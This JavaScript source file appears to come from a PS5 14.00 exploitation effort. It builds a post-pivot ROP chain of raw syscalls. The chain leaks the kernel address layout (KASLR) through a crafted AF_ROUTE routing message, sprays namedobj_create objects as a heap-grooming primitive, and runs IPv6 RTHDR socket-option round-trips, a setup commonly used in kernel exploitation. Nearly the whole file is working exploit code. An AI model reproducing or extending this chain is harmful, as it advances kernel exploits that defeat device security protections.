/*
 * Single-pivot AGGRESSIVE surface census for the PS5 14.00 bench.
 *
 * Everything runs inside the ONE POC ROP chain (build_call_sequence); nothing
 * here re-triggers the font callback. Plan = implicit getpid (slot 0) then:
 *
 *   slots  1..15  KASLR leak (proven 0x1f0/0x41 AF_ROUTE layout, re-confirm)
 *   slots 16..23  namedobj_create x8 (syscall 557) - proves our tree invokes
 *                 the confirmed grooming primitive and learns the IDs
 *   slots 24..    safe surface census:
 *                   IPv6 socket + RTHDR setsockopt/getsockopt round-trip
 *                   pipe, socketpair, mmap, sysctl(kern.version), thr_self,
 *                   aio_init
 *   last slot     benign notification
 *
 * fd discipline: every fd-consuming block runs when the lowest free fd is 5
 * (KASLR closes 5; each later block closes 5/6), so dependent calls can use
 * hardcoded 5/6. Closing an already-free fd is harmless (EBADF).
 *
 * NOT here (deferred to its own boot, on purpose): IPMI create/connect/
 * disconnect and namedobj delete. Those have free()/teardown paths that could
 * panic mid-chain; a kernel panic means the post-pivot dump never flushes, so
 * we keep this boot to proven/low-risk primitives.
 */

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

function poc_notify(request) {
  return poc_call(native_context.targets.notify_fn, [0, request, 0xc30, 0]);
}

function poc_run() {
  const calls = [];
  const push = (c) => { calls.push(c); return calls.length; };
  const meta = { kaslr_start: 1, kaslr_count: 0, namedobj_start: 0, namedobj_count: 0, tail_start: 0 };
  window.aggr = meta;

  const FD = 5;

  // Boot-level A/B switch: the builder substitutes a comma list of block names
  // to omit, so a block that hard-blocks the ROP chain can be isolated without
  // changing anything else. Empty = run everything.
  const AGGR_SKIP = 'namedobj,ipv6,sockpair,mmap,sysctl,thr_self,aio_init,notify';
  const skipped = (name) => AGGR_SKIP.indexOf(name) >= 0;

  // ---------- KASLR block (proven, slots 1..15) ----------
  const AF_ROUTE = 17, SOCK_RAW = 3;
  const SOL_SOCKET = 0xffff, SO_RCVTIMEO = 0x1006, SO_USELOOPBACK = 0x40;
  const F_SETFL = 4, O_NONBLOCK = 4;
  const RTM_GET = 4, AF_INET = 2, AF_INET6 = 28;
  const RTA_DST = 0x01, RTA_AUTHOR = 0x40;
  const MSG_SIZE = 0x1f0, DST_OFF = 0x98, AUTH_OFF = 0xf0;

  const msg = malloc(MSG_SIZE);
  for (let z = 0; z < MSG_SIZE; z += 4) write32(msg + z, 0xaaaaaaaa);
  for (let z = 0; z < DST_OFF; z += 4) write32(msg + z, 0);
  write16(msg, MSG_SIZE);
  write8(msg + 2, 5);
  write8(msg + 3, RTM_GET);
  write32(msg + 12, RTA_DST | RTA_AUTHOR);
  write32(msg + 16, 0);
  write32(msg + 20, 0x1234);
  write8(msg + DST_OFF, 0x58);
  write8(msg + DST_OFF + 1, AF_INET);
  write16(msg + DST_OFF + 2, 0xaaaa);
  write8(msg + DST_OFF + 4, 127);
  write8(msg + DST_OFF + 5, 0);
  write8(msg + DST_OFF + 6, 0);
  write8(msg + DST_OFF + 7, 1);
  write8(msg + AUTH_OFF, 0xff);
  write8(msg + AUTH_OFF + 1, AF_INET6);
  for (let m = 0; m < 14; m++) {
    write32(msg + AUTH_OFF + 2 + m * 8, m);
    write32(msg + AUTH_OFF + 2 + m * 8 + 4, 0x0000dead);
  }
  const loopback = malloc(4); write32(loopback, 1);
  const tv = malloc(16); write64(tv, 1); write64(tv + 8, 0);
  const pause = malloc(16); write64(pause, 0); write64(pause + 8, 2000000);
  const reply = malloc(0x1000);
  meta.reply = reply;

  push(poc_syscall(97, [AF_ROUTE, SOCK_RAW, 0]));                              // 1 socket
  push(poc_syscall(105, [FD, SOL_SOCKET, SO_USELOOPBACK, loopback, 4]));       // 2
  push(poc_syscall(105, [FD, SOL_SOCKET, SO_RCVTIMEO, tv, 16]));               // 3
  push(poc_syscall(92, [FD, F_SETFL, O_NONBLOCK]));                           // 4 fcntl
  push(poc_syscall(4, [FD, msg, MSG_SIZE]));                                  // 5 write
  push(poc_syscall(240, [pause, 0]));                                         // 6 nanosleep
  for (let attempt = 0; attempt < 8; attempt++) push(poc_syscall(3, [FD, reply, MSG_SIZE])); // 7..14 read
  push(poc_syscall(6, [FD]));                                                 // 15 close
  meta.kaslr_count = 15;

  // ---------- namedobj_create spray (syscall 557) ----------
  if (!skipped('namedobj')) {
    const namebuf = malloc(0x20);
    write_string(namebuf, 'aggr_spray');
    meta.namedobj_start = calls.length + 1;
    const NAMEDOBJ_N = 8;
    for (let i = 0; i < NAMEDOBJ_N; i++) {
      push(poc_syscall(557, [namebuf, 0x4141000000000000n + BigInt(i), 0]));
    }
    meta.namedobj_count = NAMEDOBJ_N;
  }

  // ---------- IPv6 RTHDR round-trip ----------
  meta.tail_start = calls.length + 1;
  if (!skipped('ipv6')) {
    const IPPROTO_IPV6 = 41, IPV6_RTHDR = 0x33;
    const rthdr = malloc(0x58);
    write8(rthdr, 0x2b);
    write8(rthdr + 1, 0x0a);   // 0x0a*8+8 = 0x58
    write8(rthdr + 2, 0x00);
    write8(rthdr + 3, 0x05);   // == byte1/2
    for (let i = 4; i < 0x58; i++) write8(rthdr + i, (i * 7 + 0x41) & 0xff);
    const rbuf = malloc(0x58);
    const rlen = malloc(4); write32(rlen, 0x58);
    meta.rthdr_buf = rbuf; meta.rthdr_len = 0x58;
    push(poc_syscall(97, [AF_INET6, 2, 0]));                                  // socket IPv6 dgram -> fd 5
    push(poc_syscall(105, [FD, IPPROTO_IPV6, IPV6_RTHDR, rthdr, 0x58]));      // setsockopt
    push(poc_syscall(118, [FD, IPPROTO_IPV6, IPV6_RTHDR, rbuf, rlen]));       // getsockopt
    push(poc_syscall(6, [FD]));                                               // close
  }

  // ---------- pipe ----------
  if (!skipped('pipe')) {
    const pipefds = malloc(8); write64(pipefds, 0);
    meta.pipefds = pipefds;
    push(poc_syscall(42, [pipefds]));
    push(poc_syscall(6, [FD]));
    push(poc_syscall(6, [FD + 1]));
  }

  // ---------- socketpair ----------
  if (!skipped('sockpair')) {
    const spfds = malloc(8); write64(spfds, 0);
    meta.spfds = spfds;
    push(poc_syscall(135, [1, 1, 0, spfds]));
    push(poc_syscall(6, [FD]));
    push(poc_syscall(6, [FD + 1]));
  }

  // ---------- mmap (anonymous, for later thread work) ----------
  if (!skipped('mmap')) {
    push(poc_syscall(477, [0, 0x4000, 3, 0x1002, -1, 0]));                    // PROT_READ|WRITE, MAP_PRIVATE|ANON
  }

  // ---------- sysctl kern.version ----------
  if (!skipped('sysctl')) {
    const scname = malloc(8); write32(scname, 1); write32(scname + 4, 4);
    const sclen = malloc(8); write64(sclen, 44);
    const scbuf = malloc(48); for (let i = 0; i < 48; i++) write8(scbuf + i, 0);
    meta.scbuf = scbuf; meta.sclen = sclen;
    push(poc_syscall(202, [scname, 2, scbuf, sclen, 0, 0]));
  }

  // ---------- thr_self ----------
  if (!skipped('thr_self')) {
    const tid = malloc(8); write64(tid, 0);
    meta.tid = tid;
    push(poc_syscall(432, [tid]));
  }

  // ---------- aio_init ----------
  if (!skipped('aio_init')) {
    push(poc_syscall(670, [0, 0, 0, 0]));
  }

  // ---------- notification ----------
  if (!skipped('notify')) {
    const request = malloc(0xc30);
    write32(request + 0x10, 0xffffffff);
    write32(request + 0x2c, 1);
    write_string(request + 0x2d, 'PS5 aggressive census. @bench');
    write_string(request + 0x42d, 'cxml://psnotification/tex_icon_system');
    push(poc_notify(request));
  }

  return calls;
}
